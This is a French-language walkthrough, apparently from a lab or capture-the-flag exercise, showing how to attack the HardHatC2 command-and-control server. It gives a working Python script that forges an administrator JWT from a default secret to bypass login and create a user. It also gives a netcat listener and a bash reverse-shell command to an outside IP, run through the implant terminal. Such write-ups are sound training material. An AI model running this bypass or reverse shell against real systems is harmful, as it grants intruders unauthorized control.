---
icon: helmet-safety
---

# HardHatC2 - 7096

{% hint style="info" %}
HardHatC2 est un framework de commande et contrôle (C2) multi-utilisateurs basé sur C# et .NET, conçu pour faciliter les engagements des équipes rouges et les tests d'intrusion. Il comprend principalement un serveur d'équipe ASP.NET, un client Blazor .NET et des implants intégrés en C#, avec la possibilité de prendre en charge des implants tiers dans d'autres langages.
{% endhint %}

<figure><img src="../.gitbook/assets/{CAF9B213-D2BF-438F-920E-62388C3679DA}.png" alt=""><figcaption></figcaption></figure>

## **Bypass d'authentification HardHat C2 :**

{% embed url="https://blog.sth.sh/hardhatc2-0-days-rce-authn-bypass-96ba683d9dd7" %}

Nous utilisons le script suivant pour contourner l'authentification et créer un nouvel utilisateur :

```python
import jwt  
import datetime  
import uuid  
import requests  
  
rhost = '127.0.0.1:5000'  
  
# Craft Admin JWT  
secret = "jtee43gt-6543-2iur-9422-83r5w27hgzaq"  
issuer = "hardhatc2.com"  
now = datetime.datetime.utcnow()  
  
expiration = now + datetime.timedelta(days=28)  
payload = {  
"sub": "HardHat_Admin",  
"jti": str(uuid.uuid4()),  
"http://schemas.xmlsoap.org/ws/2005/05/identity/claims/nameidentifier": "1",  
"iss": issuer,  
"aud": issuer,  
"iat": int(now.timestamp()),  
"exp": int(expiration.timestamp()),  
"http://schemas.microsoft.com/ws/2008/06/identity/claims/role": "Administrator"  
}  
  
token = jwt.encode(payload, secret, algorithm="HS256")  
print("Generated JWT:")  
print(token)  
  
# Use Admin JWT to create a new user 'sth_pentest' as TeamLead  
burp0_url = f"https://{rhost}/Login/Register"  
burp0_headers = {  
"Authorization": f"Bearer {token}",  
"Content-Type": "application/json"  
}  
burp0_json = {  
"password": "jordan12345",  
"role": "TeamLead",  
"username": "jordan"  
}  
r = requests.post(burp0_url, headers=burp0_headers, json=burp0_json, verify=False)  
print(r.text)
```

Le script génère l'utilisateur `jordan` avec le rôle `TeamLead`.

<figure><img src="../.gitbook/assets/image (766).png" alt=""><figcaption></figcaption></figure>

<figure><img src="../.gitbook/assets/{E9238EDA-497D-4012-8749-D86F6DDA1C96}.png" alt=""><figcaption></figcaption></figure>

## Hardhat C2 (RCE)

Sur la partie `ImplantInteract`, nous avons accès à un terminal. En exécutant la commande `whoami`, nous voyons que nous sommes connectés en tant qu'utilisateur `sergej`.

<figure><img src="../.gitbook/assets/image (767).png" alt=""><figcaption></figcaption></figure>

Nous établissons une reverse shell pour l'utilisateur `sergej` en écoutant sur le port 443 :

```bash
nc -nlvp 443
```

Et exécutons la commande suivante pour établir la connexion inversée

```bash
bash -c "bash -i >& /dev/tcp/10.10.14.163/443 0>&1"
```

<figure><img src="../.gitbook/assets/{5CF0CBAF-AF14-482B-B5CD-78B0329A1283}.png" alt="" width="563"><figcaption></figcaption></figure>
